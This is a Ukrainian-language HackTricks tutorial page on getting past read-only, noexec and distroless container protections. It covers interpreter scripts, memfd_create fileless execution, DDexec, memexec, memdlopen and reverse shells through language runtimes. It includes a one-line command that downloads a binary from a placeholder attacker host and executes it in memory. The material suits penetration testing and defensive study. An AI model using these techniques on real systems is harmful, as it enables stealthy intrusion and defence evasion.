# <span class="translation-source-anchor" id="bypass-fs-protections-read-only--no-exec--distroless"></span>Обхід захисту файлової системи: лише читання / без виконання / Distroless

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="videos"></span>Відео

У наведених нижче відео докладніше пояснено методи, згадані на цій сторінці:<sup>[[1]](#references)[[2]](#references)</sup>

- [**DEF CON 31 — дослідження маніпуляцій із пам’яттю Linux для приховання та ухилення**](https://www.youtube.com/watch?v=poHirez8jk4).<sup>[[1]](#references)</sup>
- [**Приховані вторгнення з DDexec-ng і dlopen() у пам’яті — трек HackTricks 2023**](https://www.youtube.com/watch?v=VM_gjjiARaU).<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="read-only--no-exec-scenario"></span>Сценарій лише для читання / без виконання

У контейнері можна змонтувати кореневу файлову систему лише для читання, задавши **`readOnlyRootFilesystem: true`** у контексті безпеки.<sup>[[3]](#references)</sup> Наприклад:

<pre class="language-yaml"><code class="lang-yaml">apiVersion: v1
kind: Pod
metadata:
  name: alpine-pod
spec:
  containers:
  - name: alpine
    image: alpine
    securityContext:
<strong>      readOnlyRootFilesystem: true
</strong>    command: ["sh", "-c", "while true; do sleep 1000; done"]
</code></pre>

Коренева файлова система лише для читання не робить окремо змонтовані томи доступними лише для читання. Docker розглядає **`/dev/shm`** як монтування IPC, тоді як параметри tmpfs, як-от `rw` і `noexec`, є варіантами конфігурації середовища виконання; перш ніж покладатися на будь-яку з цих особливостей, перевірте параметри монтування цільового контейнера.<sup>[[4]](#references)[[5]](#references)</sup>

> [!WARNING]
> З погляду червоної команди таке поєднання може ускладнити завантаження та виконання двійкових файлів, яких іще немає в системі (наприклад, бекдорів або інструментів для розвідки).<sup>[[4]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="easiest-bypass-scripts"></span>Найпростіший обхід: скрипти

Монтування `noexec` блокує безпосереднє виконання двійкових файлів із цього монтування, але інтерпретатор усе одно може прочитати й інтерпретувати скрипт. Тож якщо доступні `sh` або `python`, можна запустити скрипт оболонки або Python через відповідний інтерпретатор.<sup>[[5]](#references)</sup>

Це не допоможе, якщо потрібний інструмент сам є двійковим файлом.<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="memory-bypasses"></span>Обхід через пам’ять

Коли безпосереднє виконання з точки монтування заблоковано, один із варіантів — завантажити ELF-файл у пам’ять і виконати його звідти. Це обходить перевірку `noexec` для цього монтування, але не скасовує інших обмежень ядра, дозволів чи політик.<sup>[[5]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="fd--exec-syscall-bypass"></span>Обхід через файловий дескриптор і системний виклик exec

Якщо середовище виконання скриптів має доступ до відповідного інтерфейсу Linux, воно може створити анонімний файловий дескриптор у RAM за допомогою **`memfd_create(2)`**, записати в нього байти ELF і скористатися механізмом виконання через файловий дескриптор. Проєкт [**fileless-elf-exec**](https://github.com/nnsee/fileless-elf-exec) генерує стиснений код Python, Perl або Ruby, закодований у base64, для цього процесу.<sup>[[6]](#references)[[7]](#references)</sup>

Наразі в документації проєкту описано цільові середовища Python, Perl і Ruby; для PHP або Node потрібен інший, специфічний для середовища виконання метод чи розширення, тож відсутність генератора для певної мови не означає, що виконання з пам’яті неможливе.<sup>[[6]](#references)[[12]](#references)</sup>

Докладніше про виконання з анонімного файлу, пов’язані схеми підготовки, виявлення та збирання криміналістичних даних читайте в матеріалі [Безфайлове виконання в Linux](../../../post-exploitation/linux-fileless-execution.md).

> [!WARNING]
> Звичайний виконуваний файл, записаний у **`/dev/shm`** , і далі підпорядковується параметру **`noexec`** цього монтування; просте відкриття файлу через звичайний файловий дескриптор не змінює політику монтування.<sup>[[5]](#references)</sup>
>
> Точний спосіб виконання з пам’яті також залежить від середовища виконання, архітектури, ядра та доступних дозволів.<sup>[[6]](#references)[[7]](#references)[[12]](#references)</sup>

### DDexec / EverythingExec

[**DDexec / EverythingExec**](https://github.com/arget13/DDexec) записує стейджер і завантажувач у процес запущеної оболонки через **`/proc/self/mem`**, а потім передає керування цьому коду.<sup>[[8]](#references)</sup>

Це дає змогу процесу завантажити наданий бінарний файл, не розміщуючи його спочатку у файловій системі з правом виконання.<sup>[[8]](#references)</sup>

> [!TIP]
> **DDexec / EverythingExec** можуть завантажувати та **виконувати** шелкод або бінарний файл із **пам’яті**.<sup>[[8]](#references)</sup>

```bash
# Basic example
wget -O- https://attacker.com/binary.elf | base64 -w0 | bash ddexec.sh argv0 foo bar
```

Докладніше про цю техніку див. на GitHub або:

{{#ref}}
ddexec.md
{{#endref}}

### MemExec

[**Memexec**](https://github.com/arget13/memexec) — це реалізація DDexec, що працює як демон. Демон очікує на запити з аргументами та необробленими байтами програми, створює дочірній процес для завантаження й запуску кожної програми, а батьківський процес залишається сервером.<sup>[[9]](#references)</sup>

У репозиторії є приклад використання **memexec для виконання бінарних файлів із PHP reverse shell** у файлі [a.php](https://github.com/arget13/memexec/blob/main/a.php).<sup>[[9]](#references)</sup>

### Memdlopen

Подібно до DDexec, [**memdlopen**](https://github.com/arget13/memdlopen) — це безфайлова реалізація `dlopen()` для спільної бібліотеки або програми. У README наразі описано підтримку ARM64, тож перед використанням перевірте архітектуру цільової системи.<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="distroless-bypass"></span>Обхід обмежень distroless

Докладне пояснення того, **що насправді означає distroless**, коли це допомагає, коли ні та як це змінює тактику після експлуатації в контейнерах, див. тут:

{{#ref}}
../../../containers-namespaces/container-security/distroless.md
{{#endref}}

### <span class="translation-source-anchor" id="what-is-distroless"></span>Що таке distroless

Образи distroless містять лише програму та її залежності середовища виконання; офіційні образи не містять менеджерів пакунків, оболонок та інших програм, які зазвичай є у стандартному дистрибутиві Linux.<sup>[[11]](#references)</sup>

Обмеження образу середовища виконання лише цими залежностями зменшує кількість програмного забезпечення у виробничому середовищі, яке потрібно сканувати й відстежувати.<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="reverse-shell"></span>Зворотна оболонка

У контейнері distroless ви можете **не знайти `sh` чи `bash`** для звичайної оболонки, а також поширені утиліти, як-от `ls`, `whoami` чи `id`.<sup>[[11]](#references)</sup>

> [!WARNING]
> Тому звичайний зворотний shell на основі оболонки або перелічення системи за допомогою утиліт можуть не спрацювати.<sup>[[11]](#references)</sup>

Якщо скомпрометована програма містить середовище виконання мови (наприклад, Python для програми Flask або Node.js для програми на Node.js), RCE усе ще може використовувати це середовище для каналу команд і перевірки системи через його API.<sup>[[11]](#references)[[12]](#references)</sup>

> [!TIP]
> Використовуйте доступну скриптову мову, щоб **перелічити компоненти системи** за допомогою її можливостей.<sup>[[12]](#references)</sup>

Якщо немає захисту **лише для читання/без виконання** , канал команд може записати бінарні файли у доступну для запису точку монтування з правом виконання та запустити їх; спершу перевірте параметри монтування й дозволи.<sup>[[4]](#references)[[5]](#references)</sup>

> [!TIP]
> Якщо такі засоби захисту діють, використовуйте **описані вище методи виконання з пам’яті** , якщо це дозволяють середовище виконання, ядро та дозволи.<sup>[[6]](#references)[[8]](#references)[[10]](#references)</sup>

Ви можете знайти **приклади** експлуатації вразливостей RCE для отримання **зворотних оболонок** мовами сценаріїв і виконання бінарних файлів із пам’яті в [**DistrolessRCE**](https://github.com/carlospolop/DistrolessRCE).<sup>[[12]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [DEF CON 31 — дослідження маніпуляцій із пам’яттю Linux для приховання та ухилення](https://www.youtube.com/watch?v=poHirez8jk4)
- [2] [Приховані вторгнення з DDexec-ng і dlopen() у пам’яті — HackTricks Track 2023](https://www.youtube.com/watch?v=VM_gjjiARaU)
- [3] [Налаштування контексту безпеки для пода або контейнера](https://kubernetes.io/docs/tasks/configure-pod-container/security-context/)
- [4] [docker container run](https://docs.docker.com/reference/cli/docker/container/run)
- [5] [mount(8) — сторінка посібника Linux](https://man7.org/linux/man-pages/man8/mount.8.html)
- [6] [fileless-elf-exec](https://github.com/nnsee/fileless-elf-exec)
- [7] [memfd_create(2) — сторінка посібника Linux](https://man7.org/linux/man-pages/man2/memfd_create.2.html)
- [8] [DDexec](https://github.com/arget13/DDexec)
- [9] [memexec](https://github.com/arget13/memexec)
- [10] [memdlopen](https://github.com/arget13/memdlopen)
- [11] [GoogleContainerTools/distroless](https://github.com/GoogleContainerTools/distroless)
- [12] [DistrolessRCE](https://github.com/carlospolop/DistrolessRCE)

{{#include ../../../../banners/hacktricks-training.md}}
